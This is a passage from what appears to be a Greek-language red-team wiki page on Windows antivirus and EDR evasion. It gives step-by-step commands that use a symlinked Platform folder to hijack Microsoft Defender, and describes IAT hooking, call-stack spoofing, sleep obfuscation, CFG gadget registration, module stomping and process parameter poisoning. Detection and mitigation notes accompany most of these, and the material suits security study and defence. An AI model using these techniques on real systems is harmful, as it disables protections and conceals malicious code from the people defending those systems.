- Απαιτούνται τοπικά δικαιώματα διαχειριστή/SYSTEM για την εγκατάσταση/εκκίνηση μιας υπηρεσίας και ένα χρονικό παράθυρο επανεκκίνησης.
- Ο χρονισμός είναι κρίσιμος: ο στόχος δεν πρέπει να είναι ανοιχτός· η εκτέλεση κατά την εκκίνηση αποφεύγει τα κλειδώματα αρχείων.

Εντοπισμοί
- Δημιουργία διεργασίας `ClipUp.exe` με ασυνήθιστα ορίσματα, ιδίως όταν έχει ως γονική διεργασία μη τυπικούς εκκινητές, κατά την εκκίνηση ή κοντά σε αυτήν.
- Νέες υπηρεσίες που έχουν ρυθμιστεί να εκκινούν αυτόματα ύποπτα δυαδικά αρχεία και ξεκινούν σταθερά πριν από το Defender/AV. Διερευνήστε τη δημιουργία/τροποποίηση υπηρεσιών πριν από αποτυχίες εκκίνησης του Defender.
- Παρακολούθηση ακεραιότητας αρχείων για τα δυαδικά αρχεία/τους καταλόγους Platform του Defender· μη αναμενόμενες δημιουργίες/τροποποιήσεις αρχείων από διεργασίες με σημαίες προστατευμένης διεργασίας.
- Τηλεμετρία ETW/EDR: αναζητήστε διεργασίες που δημιουργήθηκαν με `CREATE_PROTECTED_PROCESS` και ασυνήθιστη χρήση επιπέδων PPL από δυαδικά αρχεία που δεν ανήκουν σε AV.

Μέτρα μετριασμού
- WDAC/Code Integrity: περιορίστε ποια υπογεγραμμένα δυαδικά αρχεία μπορούν να εκτελούνται ως PPL και από ποιες γονικές διεργασίες· αποκλείστε την κλήση του ClipUp εκτός νόμιμων περιβαλλόντων.
- Υγιεινή υπηρεσιών: περιορίστε τη δημιουργία/τροποποίηση υπηρεσιών αυτόματης εκκίνησης και παρακολουθείτε τυχόν χειραγώγηση της σειράς εκκίνησης.
- Βεβαιωθείτε ότι είναι ενεργοποιημένες η προστασία από παραποίηση του Defender και οι προστασίες πρώιμης εκκίνησης· διερευνήστε σφάλματα εκκίνησης που υποδεικνύουν αλλοίωση δυαδικών αρχείων.
- Εξετάστε το ενδεχόμενο απενεργοποίησης της δημιουργίας σύντομων ονομάτων 8.3 στους τόμους όπου φιλοξενούνται εργαλεία ασφαλείας, εφόσον αυτό είναι συμβατό με το περιβάλλον σας (δοκιμάστε το διεξοδικά).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Παραποίηση του Microsoft Defender μέσω κατάληψης συμβολικού συνδέσμου φακέλου έκδοσης πλατφόρμας

Το Windows Defender επιλέγει την πλατφόρμα από την οποία εκτελείται απαριθμώντας τους υποφακέλους κάτω από:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Επιλέγει τον υποφάκελο με τη μεγαλύτερη λεξικογραφικά συμβολοσειρά έκδοσης (π.χ. `4.18.25070.5-0`) και, στη συνέχεια, εκκινεί από εκεί τις διεργασίες υπηρεσίας του Defender (ενημερώνοντας ανάλογα τις διαδρομές υπηρεσίας/μητρώου). Αυτή η επιλογή εμπιστεύεται τις καταχωρίσεις καταλόγου, συμπεριλαμβανομένων των σημείων ανάλυσης καταλόγου (συμβολικών συνδέσμων). Ένας διαχειριστής μπορεί να το εκμεταλλευτεί για να ανακατευθύνει το Defender σε διαδρομή εγγράψιμη από εισβολέα και να επιτύχει φόρτωση DLL από παράπλευρη διαδρομή ή διακοπή της υπηρεσίας.<sup>[[21]](#references)[[22]](#references)</sup>

Προϋποθέσεις
- Τοπικός διαχειριστής (απαιτείται για τη δημιουργία καταλόγων/συμβολικών συνδέσμων στον φάκελο Platform)
- Δυνατότητα επανεκκίνησης ή ενεργοποίησης νέας επιλογής πλατφόρμας από το Defender (επανεκκίνηση υπηρεσίας κατά την εκκίνηση)
- Απαιτούνται μόνο ενσωματωμένα εργαλεία (mklink)

Γιατί λειτουργεί
- Το Defender αποκλείει τις εγγραφές στους δικούς του φακέλους, αλλά η επιλογή πλατφόρμας εμπιστεύεται τις καταχωρίσεις καταλόγου και επιλέγει την έκδοση με τη μεγαλύτερη λεξικογραφικά τιμή χωρίς να επαληθεύει ότι ο προορισμός αντιστοιχεί σε προστατευμένη/έμπιστη διαδρομή.

Βήμα προς βήμα (παράδειγμα)
1) Προετοιμάστε ένα εγγράψιμο αντίγραφο του τρέχοντος φακέλου πλατφόρμας, π.χ. `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Δημιουργήστε μέσα στον φάκελο Platform έναν συμβολικό σύνδεσμο καταλόγου με υψηλότερη έκδοση, που να δείχνει στον φάκελό σας:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Ενεργοποιήστε την επιλογή (συνιστάται επανεκκίνηση):
```cmd
shutdown /r /t 0
```
4) Επαληθεύστε ότι το MsMpEng.exe (WinDefend) εκτελείται από την ανακατευθυνόμενη διαδρομή:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Θα πρέπει να δείτε τη νέα διαδρομή διεργασίας κάτω από το `C:\TMP\AV\` και τη διαμόρφωση υπηρεσίας/μητρώου να αντικατοπτρίζει αυτήν την τοποθεσία.

Επιλογές μετά την εκμετάλλευση
- Φόρτωση DLL από παράπλευρη διαδρομή/εκτέλεση κώδικα: Αποθέστε/αντικαταστήστε DLL που φορτώνει το Defender από τον κατάλογο της εφαρμογής του, ώστε να εκτελεστεί κώδικας στις διεργασίες του Defender. Δείτε την παραπάνω ενότητα: [Φόρτωση DLL από παράπλευρη διαδρομή και διαμεσολάβηση](#dll-sideloading--proxying).
- Τερματισμός/άρνηση υπηρεσίας: Καταργήστε τον συμβολικό σύνδεσμο έκδοσης, ώστε στην επόμενη εκκίνηση η διαμορφωμένη διαδρομή να μην επιλύεται και το Defender να αποτυγχάνει να εκκινήσει:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Σημειώστε ότι αυτή η τεχνική δεν παρέχει από μόνη της κλιμάκωση προνομίων· απαιτεί δικαιώματα διαχειριστή.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Hooking API/IAT + πλαστογράφηση στοίβας κλήσεων με PIC (τύπου Crystal Kit)

Οι ομάδες red team μπορούν να μεταφέρουν την αποφυγή εντοπισμού κατά τον χρόνο εκτέλεσης από το εμφύτευμα C2 στην ίδια τη μονάδα-στόχο, κάνοντας hooking στον Πίνακα Διευθύνσεων Εισαγωγών (IAT) και δρομολογώντας επιλεγμένα API μέσω κώδικα ανεξάρτητου θέσης (PIC) που ελέγχεται από τον εισβολέα. Έτσι, η αποφυγή εντοπισμού επεκτείνεται πέρα από το μικρό σύνολο API που διαθέτουν πολλά κιτ (π.χ. CreateProcessA) και οι ίδιες προστασίες εφαρμόζονται επίσης σε BOF και DLL μετα-εκμετάλλευσης.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Προσέγγιση υψηλού επιπέδου
- Τοποθετήστε ένα blob PIC μαζί με τη μονάδα-στόχο, χρησιμοποιώντας έναν ανακλαστικό φορτωτή (ως πρόθεμα ή συνοδευτικό). Το PIC πρέπει να είναι αυτόνομο και ανεξάρτητο θέσης.
- Καθώς φορτώνεται η DLL του κεντρικού υπολογιστή, διατρέξτε το IMAGE_IMPORT_DESCRIPTOR και τροποποιήστε τις εγγραφές IAT για τις εισαγωγές-στόχους (π.χ. CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc), ώστε να δείχνουν σε λεπτούς wrappers PIC.
- Κάθε wrapper PIC εφαρμόζει τεχνικές αποφυγής εντοπισμού πριν καλέσει την πραγματική διεύθυνση API. Συνήθεις τεχνικές αποφυγής περιλαμβάνουν:
  - Απόκρυψη/επαναφορά μνήμης γύρω από την κλήση (π.χ. κρυπτογράφηση περιοχών beacon, RWX→RX, αλλαγή ονομάτων/δικαιωμάτων σελίδων) και κατόπιν επαναφορά.
  - Πλαστογράφηση στοίβας κλήσεων: δημιουργήστε μια αβλαβή στοίβα και μεταβείτε στο API-στόχο, ώστε η ανάλυση της στοίβας κλήσεων να εντοπίζει τα αναμενόμενα πλαίσια.<sup>[[9]](#references)</sup>
- Για συμβατότητα, εξαγάγετε μια διεπαφή ώστε ένα σενάριο Aggressor (ή ισοδύναμο) να μπορεί να δηλώνει ποια API θα γίνεται hooking για Beacon, BOF και DLL μετα-εκμετάλλευσης.

Γιατί να χρησιμοποιήσετε hooking IAT εδώ
- Λειτουργεί με οποιονδήποτε κώδικα χρησιμοποιεί την εισαγωγή στο οποίο γίνεται hooking, χωρίς να τροποποιείται ο κώδικας του εργαλείου ή να βασίζεται στο Beacon για τη διαμεσολάβηση συγκεκριμένων API.
- Καλύπτει DLL μετα-εκμετάλλευσης: το hooking στο LoadLibrary* σάς επιτρέπει να παρεμβαίνετε στη φόρτωση μονάδων (π.χ. System.Management.Automation.dll, clr.dll) και να εφαρμόζετε την ίδια απόκρυψη/αποφυγή μέσω στοίβας στις κλήσεις API τους.
- Επαναφέρει την αξιόπιστη χρήση εντολών μετα-εκμετάλλευσης που δημιουργούν διεργασίες απέναντι σε ανιχνεύσεις που βασίζονται στη στοίβα κλήσεων, μέσω wrapper για τα CreateProcessA/W.

Σχηματικό παράδειγμα hooking IAT (ψευδοκώδικας x64 C/C++)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Σημειώσεις
- Εφαρμόστε την τροποποίηση μετά τις μετεγκαταστάσεις/ASLR και πριν από την πρώτη χρήση της εισαγωγής. Ανακλαστικοί φορτωτές όπως οι TitanLdr/AceLdr παρουσιάζουν hooking κατά τη διάρκεια του DllMain της φορτωμένης μονάδας.
- Κρατήστε τους wrappers μικρούς και ασφαλείς για PIC· επιλύστε το πραγματικό API μέσω της αρχικής τιμής IAT που καταγράψατε πριν από την τροποποίηση ή μέσω του LdrGetProcedureAddress.
- Χρησιμοποιήστε μεταβάσεις RW → RX για το PIC και αποφύγετε να αφήνετε σελίδες εγγράψιμες και εκτελέσιμες.

Stub πλαστογράφησης στοίβας κλήσεων
- Τα stub PIC τύπου Draugr δημιουργούν μια πλαστή αλυσίδα κλήσεων (διευθύνσεις επιστροφής σε αβλαβείς μονάδες) και έπειτα μεταβαίνουν στο πραγματικό API.
- Έτσι παρακάμπτονται ανιχνεύσεις που αναμένουν κανονικές στοίβες από Beacon/BOF κατά τις κλήσεις σε ευαίσθητα API.
- Συνδυάστε τις μεθόδους αποκοπής στοίβας/ραφής στοίβας, ώστε να βρίσκεστε μέσα στα αναμενόμενα πλαίσια πριν από το πρόλογο του API.

Ενσωμάτωση στις επιχειρησιακές λειτουργίες
- Προσθέστε τον ανακλαστικό φορτωτή στην αρχή των DLL μετά την εκτέλεση, ώστε το PIC και τα hooks να αρχικοποιούνται αυτόματα κατά τη φόρτωση του DLL.
- Χρησιμοποιήστε ένα σενάριο Aggressor για να καταχωρίσετε τα API-στόχους, ώστε τα Beacon και BOF να επωφελούνται διαφανώς από την ίδια διαδρομή αποφυγής χωρίς αλλαγές στον κώδικα.

Ζητήματα ανίχνευσης/DFIR
- Ακεραιότητα IAT: καταχωρίσεις που επιλύονται σε διευθύνσεις μη εικόνας (heap/ανώνυμες)· περιοδική επαλήθευση των δεικτών εισαγωγών.
- Ανωμαλίες στοίβας: διευθύνσεις επιστροφής που δεν ανήκουν σε φορτωμένες εικόνες· απότομες μεταβάσεις σε PIC εκτός εικόνας· ασυνεπής αλυσίδα προέλευσης RtlUserThreadStart.
- Τηλεμετρία φορτωτή: εγγραφές εντός διεργασίας στην IAT, πρώιμη δραστηριότητα DllMain που τροποποιεί τα import thunks, μη αναμενόμενες περιοχές RX που δημιουργούνται κατά τη φόρτωση.
- Αποφυγή φόρτωσης εικόνας: αν κάνετε hooking του LoadLibrary*, παρακολουθήστε ύποπτες φορτώσεις assemblies αυτοματοποίησης/CLR που συσχετίζονται με συμβάντα απόκρυψης μνήμης.

Σχετικά δομικά στοιχεία και παραδείγματα
- Ανακλαστικοί φορτωτές που εκτελούν επιδιόρθωση IAT κατά τη φόρτωση (π.χ. TitanLdr, AceLdr)
- Hooks απόκρυψης μνήμης (π.χ. simplehook) και PIC αποκοπής στοίβας (stackcutting)
- Stubs πλαστογράφησης στοίβας κλήσεων PIC (π.χ. Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Hooking IAT κατά την εισαγωγή + συσκότιση ύπνου (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Hooks IAT κατά την εισαγωγή μέσω ενός μόνιμου PICO

Αν ελέγχετε έναν ανακλαστικό φορτωτή, μπορείτε να κάνετε hooking των εισαγωγών **κατά τη διάρκεια του** `ProcessImports()`, αντικαθιστώντας τον δείκτη `GetProcAddress` του φορτωτή με έναν προσαρμοσμένο resolver που ελέγχει πρώτα τα hooks:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Δημιουργήστε ένα **μόνιμο PICO** (ανθεκτικό αντικείμενο PIC) που παραμένει ενεργό αφού το προσωρινό PIC του φορτωτή αποδεσμεύσει τη μνήμη του.
- Εξαγάγετε μια συνάρτηση `setup_hooks()` που αντικαθιστά τον resolver εισαγωγών του φορτωτή (π.χ. `funcs.GetProcAddress = _GetProcAddress`).
- Στο `_GetProcAddress`, παραλείψτε τις εισαγωγές κατά ordinal και χρησιμοποιήστε αναζήτηση hook βάσει κατακερματισμού, όπως `__resolve_hook(ror13hash(name))`. Αν υπάρχει hook, επιστρέψτε το· διαφορετικά, αναθέστε την κλήση στην πραγματική `GetProcAddress`.
- Καταχωρίστε τους στόχους hook κατά τη σύνδεση με καταχωρίσεις Crystal Palace `addhook "MODULE$Func" "hook"`. Το hook παραμένει έγκυρο, επειδή βρίσκεται μέσα στο μόνιμο PICO.

Έτσι επιτυγχάνεται **ανακατεύθυνση IAT κατά την εισαγωγή** χωρίς επιδιόρθωση της ενότητας κώδικα του φορτωμένου DLL μετά τη φόρτωση.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Εξαναγκασμός εισαγωγών που επιδέχονται hooking όταν ο στόχος χρησιμοποιεί περιήγηση στο PEB

Τα hooks κατά την εισαγωγή ενεργοποιούνται μόνο αν η συνάρτηση υπάρχει πράγματι στην IAT του στόχου. Αν μια μονάδα επιλύει API μέσω περιήγησης στο PEB και κατακερματισμού (χωρίς καταχώριση εισαγωγής), εξαναγκάστε μια πραγματική εισαγωγή, ώστε να την εντοπίσει η διαδρομή `ProcessImports()` του φορτωτή:

- Αντικαταστήστε την επίλυση εξαγωγών βάσει κατακερματισμού (π.χ. `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) με άμεση αναφορά, όπως `&WaitForSingleObject`.
- Ο μεταγλωττιστής δημιουργεί μια εγγραφή IAT, επιτρέποντας την παρεμβολή όταν ο ανακλαστικός φορτωτής επιλύει τις εισαγωγές.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Απόκρυψη ύπνου/αδράνειας τύπου Ekko χωρίς επιδιόρθωση του `Sleep()`

Αντί να επιδιορθώσετε το `Sleep`, αγκιστρώστε τις **πραγματικές λειτουργίες αναμονής/IPC** που χρησιμοποιεί το εμφύτευμα (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Για μεγάλες αναμονές, τυλίξτε την κλήση σε μια αλυσίδα απόκρυψης τύπου Ekko που κρυπτογραφεί την εικόνα στη μνήμη κατά την αδράνεια:<sup>[[31]](#references)[[27]](#references)</sup>

- Χρησιμοποιήστε το `CreateTimerQueueTimer` για να προγραμματίσετε μια ακολουθία επανακλήσεων που καλούν το `NtContinue` με προσαρμοσμένα πλαίσια `CONTEXT`.
- Τυπική αλυσίδα (x64): ορίστε την εικόνα σε `PAGE_READWRITE` → κρυπτογραφήστε με RC4 μέσω του `advapi32!SystemFunction032` σε ολόκληρη την αντιστοιχισμένη εικόνα → εκτελέστε την αποκλειστική αναμονή → αποκρυπτογραφήστε με RC4 → **επαναφέρετε τα δικαιώματα ανά ενότητα** διασχίζοντας τις ενότητες PE → δηλώστε την ολοκλήρωση.
- Το `RtlCaptureContext` παρέχει ένα πρότυπο `CONTEXT`· κλωνοποιήστε το σε πολλαπλά πλαίσια και ορίστε τους καταχωρητές (`Rip/Rcx/Rdx/R8/R9`) ώστε να εκτελέσετε κάθε βήμα.

Λειτουργική λεπτομέρεια: επιστρέψτε «επιτυχία» για μεγάλες αναμονές (π.χ. `WAIT_OBJECT_0`), ώστε η καλούσα να συνεχίσει ενώ η εικόνα είναι καλυμμένη. Αυτό το μοτίβο αποκρύπτει τη μονάδα από τους σαρωτές κατά τα διαστήματα αδράνειας και αποφεύγει την κλασική υπογραφή «επιδιορθωμένου `Sleep()`».

Ιδέες ανίχνευσης (βάσει τηλεμετρίας)
- Ριπές επανακλήσεων `CreateTimerQueueTimer` που δείχνουν στο `NtContinue`.
- Χρήση του `advapi32!SystemFunction032` σε μεγάλα συνεχόμενα buffer μεγέθους εικόνας.
- Εφαρμογή `VirtualProtect` σε μεγάλο εύρος, ακολουθούμενη από προσαρμοσμένη επαναφορά δικαιωμάτων ανά ενότητα.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Καταχώριση CFG κατά την εκτέλεση για gadget απόκρυψης ύπνου

Σε στόχους με ενεργοποιημένο CFG, το πρώτο έμμεσο άλμα σε gadget μέσα σε συνάρτηση, όπως το `jmp [rbx]` ή το `jmp rdi`, συνήθως προκαλεί κατάρρευση της διεργασίας με `STATUS_STACK_BUFFER_OVERRUN`, επειδή το gadget δεν υπάρχει στα μεταδεδομένα CFG της μονάδας. Για να διατηρήσετε ενεργές τις αλυσίδες τύπου Ekko/Kraken μέσα σε ενισχυμένες διεργασίες:<sup>[[30]](#references)</sup>

- Καταχωρίστε κάθε έμμεσο προορισμό που χρησιμοποιεί η αλυσίδα με `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` και εγγραφές `CFG_CALL_TARGET_VALID`.
- Για διευθύνσεις μέσα σε φορτωμένες εικόνες (`ntdll`, `kernel32`, `advapi32`), το `MEMORY_RANGE_ENTRY` πρέπει να ξεκινά από τη **βάση της εικόνας** και να καλύπτει το **πλήρες μέγεθος της εικόνας**.
- Για περιοχές που έχουν αντιστοιχιστεί χειροκίνητα/PIC/έχουν υποστεί stomping, χρησιμοποιήστε αντί γι' αυτό τη **βάση εκχώρησης** και το μέγεθος εκχώρησης.
- Επισημάνετε όχι μόνο το gadget διανομής, αλλά και τις εξαγόμενες συναρτήσεις στις οποίες γίνεται έμμεση κλήση (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, κλήσεις συστήματος αναμονής/συμβάντων), καθώς και τυχόν εκτελέσιμες ενότητες ελεγχόμενες από τον επιτιθέμενο που θα γίνουν έμμεσοι προορισμοί.

Έτσι, οι αλυσίδες ύπνου τύπου ROP/JOP παύουν να «λειτουργούν μόνο σε διεργασίες χωρίς CFG» και γίνονται επαναχρησιμοποιήσιμο πρωτόγονο για τα `explorer.exe`, προγράμματα περιήγησης, το `svchost.exe` και άλλα τελικά σημεία που έχουν μεταγλωττιστεί με `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Ασφαλής για CET παραποίηση στοίβας για νήματα σε αναστολή

Η πλήρης αντικατάσταση του `CONTEXT` είναι θορυβώδης και μπορεί να προκαλέσει προβλήματα σε συστήματα με CET Shadow Stack, επειδή ένα πλαστογραφημένο `Rip` πρέπει και πάλι να συμφωνεί με τη σκιά στοίβα υλικού. Ένα ασφαλέστερο μοτίβο απόκρυψης κατά την αναστολή είναι:<sup>[[30]](#references)</sup>

- Επιλέξτε ένα άλλο νήμα στην ίδια διεργασία και διαβάστε τα όρια στοίβας `NT_TIB` / TEB του (`StackBase`, `StackLimit`) μέσω του `NtQueryInformationThread`.
- Δημιουργήστε αντίγραφο ασφαλείας του πραγματικού TEB/TIB του τρέχοντος νήματος.
- Αποτυπώστε το πραγματικό πλαίσιο ύπνου με τη `GetThreadContext`.
- Αντιγράψτε **μόνο** το πραγματικό `Rip` στο πλαστογραφημένο πλαίσιο, αφήνοντας ανέπαφη την πλαστογραφημένη κατάσταση `Rsp`/στοίβας.
- Κατά το διάστημα ύπνου, αντιγράψτε το `NT_TIB` του πλαστογραφημένου νήματος στο τρέχον TEB, ώστε οι ανιχνευτές στοίβας να ξετυλίγουν το πλαίσιο εντός ενός έγκυρου εύρους στοίβας.
- Αφού ολοκληρωθεί η αναμονή, επαναφέρετε το αρχικό TIB και το πλαίσιο του νήματος.

Έτσι διατηρείται ένας δείκτης εντολής συμβατός με το CET, ενώ παραπλανώνται οι ανιχνευτές στοίβας του EDR που εμπιστεύονται τα μεταδεδομένα στοίβας του TEB για να επικυρώνουν το ξετύλιγμα.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Εναλλακτική βασισμένη σε APC: Kraken Mask

Αν η αποστολή μέσω ουράς χρονοδιακόπτη αφήνει υπερβολικά αναγνωρίσιμα ίχνη, η ίδια ακολουθία ύπνου-κρυπτογράφησης-πλαστογράφησης-επαναφοράς μπορεί να εκτελεστεί από ένα βοηθητικό νήμα σε αναστολή, χρησιμοποιώντας ουρές APC:<sup>[[27]](#references)</sup>

- Δημιουργήστε ένα βοηθητικό νήμα με σημείο εισόδου τη `NtTestAlert`.
- Τοποθετήστε σε ουρά τα προετοιμασμένα πλαίσια/APC `CONTEXT` με τη `NtQueueApcThread` και αδειάστε την ουρά τους με τη `NtAlertResumeThread`.
- Αποθηκεύστε την κατάσταση της αλυσίδας στον σωρό και όχι στη στοίβα του βοηθητικού νήματος, για να αποφύγετε την εξάντληση της προεπιλεγμένης στοίβας νήματος των 64 KB.
- Χρησιμοποιήστε τη `NtSignalAndWaitForSingleObject` για να σηματοδοτήσετε ατομικά το συμβάν έναρξης και να αποκλείσετε το νήμα.
- Αναστείλετε το κύριο νήμα πριν από την επαναφορά του TIB/πλαισίου (`NtSuspendThread` → επαναφορά → `NtResumeThread`), ώστε να περιορίσετε το χρονικό παράθυρο αγώνα κατά το οποίο ένας σαρωτής θα μπορούσε να εντοπίσει μια μερικώς επαναφερμένη στοίβα.

Έτσι, η υπογραφή `CreateTimerQueueTimer` + `NtContinue` αντικαθίσταται από μια υπογραφή βοηθητικού νήματος/APC, διατηρώντας παράλληλα τους ίδιους στόχους κάλυψης RC4 και πλαστογράφησης στοίβας.

Πρόσθετες ιδέες ανίχνευσης
- Χρήση της `NtSetInformationVirtualMemory` με την `VmCfgCallTargetInformation` λίγο πριν από ύπνους, αναμονές ή αποστολή APC.
- Χρήση των `GetThreadContext`/`SetThreadContext` γύρω από τις `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` ή `ConnectNamedPipe`.
- Κλήση της `NtQueryInformationThread` και κατόπιν απευθείας εγγραφή στα όρια στοίβας του TEB/TIB του τρέχοντος νήματος.
- Αλυσίδες `NtQueueApcThread`/`NtAlertResumeThread` που καταλήγουν έμμεσα στις `SystemFunction032`, `VirtualProtect` ή σε βοηθητικές συναρτήσεις επαναφοράς δικαιωμάτων τμημάτων.
- Επαναλαμβανόμενη χρήση σύντομων υπογραφών gadget, όπως `FF 23` (`jmp [rbx]`) ή `FF E7` (`jmp rdi`), ως σημείων αλλαγής ροής εκτέλεσης μέσα σε υπογεγραμμένες μονάδες.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Ακριβής καταπάτηση μονάδων

Η καταπάτηση μονάδων εκτελεί ωφέλιμα φορτία από την ενότητα **`.text` ενός DLL που έχει ήδη αντιστοιχιστεί στη μνήμη της διεργασίας-στόχου** , αντί να δεσμεύει εμφανή ιδιωτική εκτελέσιμη μνήμη ή να φορτώνει ένα νέο αναλώσιμο DLL. Ο στόχος επανεγγραφής πρέπει να είναι μια **φορτωμένη εικόνα με αντίστοιχο αρχείο στον δίσκο** , της οποίας ο χώρος κώδικα μπορεί να φιλοξενήσει το ωφέλιμο φορτίο χωρίς να αλλοιωθούν διαδρομές κώδικα που εξακολουθεί να χρειάζεται η διεργασία.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Αξιόπιστη επιλογή στόχου

Η αφελής καταπάτηση κοινών μονάδων, όπως οι `uxtheme.dll` ή `comctl32.dll`, είναι επισφαλής: το DLL μπορεί να μην έχει φορτωθεί στην απομακρυσμένη διεργασία, ενώ μια υπερβολικά μικρή περιοχή κώδικα θα προκαλέσει κατάρρευση της διεργασίας. Μια πιο αξιόπιστη διαδικασία είναι η εξής:

1. Απαριθμήστε τις λειτουργικές μονάδες της διεργασίας-στόχου και διατηρήστε μια **λίστα συμπερίληψης μόνο ονομάτων** των DLL που έχουν ήδη φορτωθεί.
2. Δημιουργήστε πρώτα το ωφέλιμο φορτίο και καταγράψτε το **ακριβές μέγεθος σε byte**.
3. Σαρώστε υποψήφια DLL στον δίσκο και συγκρίνετε το **`.text` `Misc_VirtualSize`** της ενότητας PE με το μέγεθος του ωφέλιμου φορτίου. Αυτό έχει μεγαλύτερη σημασία από το μέγεθος του αρχείου, επειδή αντικατοπτρίζει το μέγεθος της εκτελέσιμης ενότητας **όταν αντιστοιχίζεται στη μνήμη**.
4. Αναλύστε τον **Πίνακα Διευθύνσεων Εξαγωγών (EAT)** και επιλέξτε το RVA μιας εξαγόμενης συνάρτησης ως αρχική μετατόπιση για την αντικατάσταση.
5. Υπολογίστε την **ακτίνα επίδρασης**: αν το ωφέλιμο φορτίο υπερβαίνει τα όρια της επιλεγμένης συνάρτησης, θα αντικαταστήσει γειτονικές εξαγωγές που βρίσκονται μετά από αυτήν στη μνήμη.

Συνήθεις βοηθητικές λειτουργίες αναγνώρισης/επιλογής που συναντώνται στην πράξη:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Λειτουργικές σημειώσεις
- Προτιμήστε DLL που είναι **ήδη φορτωμένα** στην απομακρυσμένη διεργασία, για να αποφύγετε την τηλεμετρία από το `LoadLibrary`/τις απροσδόκητες φορτώσεις εικόνων.
- Προτιμήστε εξαγόμενες συναρτήσεις που εκτελούνται σπάνια από την εφαρμογή-στόχο· διαφορετικά, οι κανονικές διαδρομές κώδικα ενδέχεται να φτάσουν στα τροποποιημένα byte πριν ή μετά τη δημιουργία του νήματος.
- Για μεγάλα εμφυτεύματα συχνά χρειάζεται να αλλάξει η ενσωμάτωση του shellcode από κυριολεκτική συμβολοσειρά σε **πίνακα byte/αρχικοποιητή με άγκιστρα** , ώστε ολόκληρο το buffer να αναπαρίσταται σωστά στον πηγαίο κώδικα του injector.

Ιδέες για ανίχνευση
- Απομακρυσμένες εγγραφές σε **εκτελέσιμες σελίδες που υποστηρίζονται από εικόνα** (`MEM_IMAGE`, `PAGE_EXECUTE*`) αντί για τις συνηθέστερες ιδιωτικές εκχωρήσεις RWX/RX.
- Σημεία εισόδου εξαγωγών των οποίων τα byte στη μνήμη δεν ταιριάζουν πλέον με το αντίστοιχο αρχείο στον δίσκο.
- Απομακρυσμένα νήματα ή ανακατευθύνσεις περιβάλλοντος εκτέλεσης που ξεκινούν μέσα σε μια νόμιμη εξαγόμενη συνάρτηση DLL, της οποίας τα πρώτα byte τροποποιήθηκαν πρόσφατα.
- Ύποπτες ακολουθίες `VirtualProtect(Ex)` / `WriteProcessMemory` σε σελίδες `.text` DLL, ακολουθούμενες από δημιουργία νήματος.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Δηλητηρίαση παραμέτρων διεργασίας (P3)

Η δηλητηρίαση παραμέτρων διεργασίας (P3) είναι μια τεχνική **εισαγωγής σε διεργασία / αποφυγής EDR** που παρακάμπτει την κλασική διαδρομή απομακρυσμένης εγγραφής (`VirtualAllocEx` + `WriteProcessMemory`). Αντί να αντιγράφει byte σε έναν ήδη εκτελούμενο στόχο, εκμεταλλεύεται το γεγονός ότι τα Windows **αντιγράφουν επιλεγμένες παραμέτρους εκκίνησης του `CreateProcessW` στη θυγατρική διεργασία** και τις αποθηκεύουν μέσα στο `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Μεταφορείς δεδομένων που μπορούν να δηλητηριαστούν και αντιγράφονται από το `CreateProcessW`

Χρήσιμοι μεταφορείς δεδομένων είναι οι εξής:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (με `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Πρακτικοί περιορισμοί των μεταφορέων δεδομένων:

